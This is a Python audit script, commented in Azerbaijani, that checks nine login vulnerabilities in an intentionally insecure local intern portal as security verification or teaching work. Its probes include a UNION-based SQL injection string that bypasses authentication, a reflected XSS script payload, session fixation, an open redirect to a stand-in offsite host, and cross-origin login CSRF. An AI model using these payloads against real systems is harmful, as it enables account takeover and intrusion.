#!/usr/bin/env python3
"""app/intern_portal_insecure.py uzerinde V1..V9 zeifliklerinin tehlukesiz
shekilde tesdiqlenmesi.

Bu skript yalniz bu layihenin ozunun ishe saldigi, 127.0.0.1-deki müveqqeti
proses ile danishir (bax: local_harness.spin_up). Hech bir xarici sorgu
gonderilmir -- V7 (open redirect) ve V8 (CSRF Origin) testlerinde
istifade olunan xarici gorunen deyerler (`https://example-offsite.invalid/...`)
HECH VAXT faktiki chagirilmir, yalniz serverin qaytardigi basliqlar oxunur.
"""
import statistics
import sys
import time

sys.dont_write_bytecode = True
from local_harness import EvidenceLog, spin_up  # noqa: E402
from vulnerabilities_catalog import self_check  # noqa: E402


def sha1_hex(text):
    import hashlib
    return hashlib.sha1(text.encode()).hexdigest()


def probe_v1_sql_injection(srv, log):
    log.heading("V1  SQL Injection ilə autentifikasiyanın yan keçilməsi")
    broken = srv.attempt_login("o'", "whatever")
    log.write(broken.as_transcript())
    log.assert_case("V1", "Tek dirnaq daxili sorgu xetasi yaradir",
                    broken.status == 500 and "xetasi" in broken.notice_text())

    forged_row = "nobody' UNION SELECT 'coordinator','%s','coordinator' -- " % sha1_hex("x")
    bypass = srv.attempt_login(forged_row, "x")
    log.write(bypass.as_transcript())
    board = srv.request("GET", "/portal/dashboard", cookies={"portal_sid": bypass.cookie("portal_sid")})
    log.assert_case("V1", "Heqiqi passphrase bilinmeden coordinator panelinin achilmasi",
                    bypass.status == 302 and "<b>coordinator</b>" in board.text)


def probe_v2_weak_hashing(srv, log):
    log.heading("V2  Passphrase-lərin duzsuz SHA-1 hash ilə saxlanması")
    import sqlite3
    con = sqlite3.connect(srv.db_path)
    rows = con.execute("SELECT handle, secret_hash FROM interns ORDER BY id").fetchall()
    con.close()
    for handle, digest in rows:
        log.write("  %-16s %s  (uzunluq=%d)" % (handle, digest, len(digest)))
    table = dict(rows)
    log.assert_case("V2", "Hash 40 hex simvoldur (SHA-1 imzasi, duzsuz)",
                    all(len(v) == 40 for v in table.values()))
    log.assert_case("V2", "Eyni passphrase-li iki mentorun hash-i eynidir (duz yoxdur)",
                    table.get("mentor.aliyev") == table.get("mentor.quliyev"))


def probe_v3_no_throttle(srv, log):
    log.heading("V3  Brute-force / rate-limit qorunmasının olmaması")
    start = time.perf_counter()
    statuses = [srv.attempt_login("coordinator", "wrong-%d" % i).status for i in range(25)]
    elapsed = time.perf_counter() - start
    log.write("Ardicil 25 sehv cehdin statuslari: " + str(statuses))
    log.write("Olchu: 25 cehd %.3f saniyede getdi (~%.0f cehd/san, tam suretle, hech bir gecikme yoxdur)"
              % (elapsed, 25 / elapsed if elapsed else 0))
    log.assert_case("V3", "25 ardicil sehv cehdden sonra belə gecikme/bloklama yoxdur",
                    all(code == 401 for code in statuses))


def probe_v4_enumeration(srv, log):
    log.heading("V4  İstifadəçi hesablarının aşkarlanması (User Enumeration)")
    unknown = srv.attempt_login("no-such-handle", "whatever-wrong")
    known = srv.attempt_login("coordinator", "whatever-wrong")
    log.write("Movcud olmayan handle -> " + repr(unknown.notice_text()))
    log.write("Movcud handle, sehv passphrase -> " + repr(known.notice_text()))
    log.assert_case("V4", "Iki hal ucun fergli bildirish metni qaytarilir",
                    unknown.notice_text() != known.notice_text() and unknown.status == known.status == 401)

    log.heading("V4b  Melumat ucun: cavab vaxti ile de hesab movcudlugu sizir")
    unknown_times = []
    for i in range(4):
        t0 = time.perf_counter()
        srv.attempt_login("no-such-handle-%d" % i, "whatever-wrong")
        unknown_times.append(time.perf_counter() - t0)
    known_times = []
    for i in range(4):
        t0 = time.perf_counter()
        srv.attempt_login("coordinator", "wrong-timing-%d" % i)
        known_times.append(time.perf_counter() - t0)
    avg_unknown, avg_known = statistics.mean(unknown_times), statistics.mean(known_times)
    log.write("Orta cavab vaxti -- mevcud olmayan hesab: %.1f ms, mevcud hesab: %.1f ms"
              % (avg_unknown * 1000, avg_known * 1000))
    log.write("(Bu yalniz melumat ucundur -- V4-un esas subutu mesaj ferqidir, hech bir assert yoxdur,"
              " cunki vaxt ferqi ishe/maskine gore deyishe biler.)")


def probe_v5_reflected_xss(srv, log):
    log.heading("V5  Reflected XSS: istifadəçi daxiletməsinin escape edilməməsi")
    # Tek dirnaq V1-deki SQL xetasini (500) yaradardi, ona gore qosha dirnaq
    payload = '<script>alert("nvpl-xss-poc")</script>'
    reply = srv.attempt_login(payload, "whatever-wrong")
    log.write(reply.as_transcript())
    log.assert_case("V5", "Cavab govdesinde payload ESCAPE OLUNMAMISH (ICRA oluna bilen) shekilde var",
                    reply.status == 401 and payload in reply.text)


def probe_v6_session_weakness(srv, log):
    log.heading("V6  Zəif sessiya idarəsi və cookie bayraqlarının olmaması")
    planted_sid = "offsite-planted-session-id"
    reply = srv.attempt_login("coordinator", "Coord-2024!", cookies={"portal_sid": planted_sid})
    log.write(reply.as_transcript())
    log.assert_case("V6", "Hucumchunun oncden ashiladigi sid girishden sonra da eynen qalir",
                    reply.cookie("portal_sid") == planted_sid or not reply.cookie("portal_sid"))
    board = srv.request("GET", "/portal/dashboard", cookies={"portal_sid": planted_sid})
    log.assert_case("V6", "O sid ile panel coordinator kimi achilir (fixation)",
                    "<b>coordinator</b>" in board.text)
    set_cookie_value = reply.header("Set-Cookie") or ""
    log.assert_case("V6", "Cookie-de HttpOnly/Secure/SameSite bayraqlari yoxdur",
                    all(flag not in set_cookie_value for flag in ("HttpOnly", "Secure", "SameSite")))


def probe_v7_open_redirect(srv, log):
    log.heading("V7  Yoxlanılmayan next parametri ilə açıq yönləndirmə (Open Redirect)")
    offsite = "https://example-offsite.invalid/collect?from=intern-portal"
    reply = srv.attempt_login("coordinator", "Coord-2024!", next_url=offsite)
    log.write(reply.as_transcript())
    log.assert_case("V7", "Login ugurlu olanda Location basligi xarici gorunen ünvana yonlenir",
                    reply.status == 302 and reply.header("Location") == offsite)


def probe_v8_login_csrf(srv, log):
    log.heading("V8  Login CSRF (Origin yoxlamasının olmaması)")
    reply = srv.attempt_login("coordinator", "Coord-2024!",
                              extra_headers={"Origin": "https://example-offsite.invalid"})
    log.write(reply.as_transcript())
    log.assert_case("V8", "Fergli Origin-den gelen cross-site POST normal qebul edilir",
                    reply.status == 302)


def probe_v9_missing_headers(srv, log):
    log.heading("V9  Brauzer təhlükəsizlik header-lərinin olmaması")
    reply = srv.request("GET", "/portal/login")
    log.write(reply.as_transcript())
    missing = [h for h in ("X-Frame-Options", "Content-Security-Policy",
                            "X-Content-Type-Options", "Cache-Control")
              if reply.header(h) is None]
    log.write("Chatishmayan basliqlar: " + str(missing))
    log.assert_case("V9", "X-Frame-Options, CSP, X-Content-Type-Options, Cache-Control heç biri yoxdur",
                    set(missing) == {"X-Frame-Options", "Content-Security-Policy",
                                     "X-Content-Type-Options", "Cache-Control"})


def main():
    self_check()
    log = EvidenceLog("insecure_build_transcript.txt",
                      "NVPL Login Audit -- INSECURE build yoxlamasi")
    with spin_up("intern_portal_insecure.py") as srv:
        probe_v1_sql_injection(srv, log)
        probe_v2_weak_hashing(srv, log)
        probe_v3_no_throttle(srv, log)
        probe_v4_enumeration(srv, log)
        probe_v5_reflected_xss(srv, log)
        probe_v6_session_weakness(srv, log)
        probe_v7_open_redirect(srv, log)
        probe_v8_login_csrf(srv, log)
        probe_v9_missing_headers(srv, log)
    return log.finish()


if __name__ == "__main__":
    sys.exit(main())
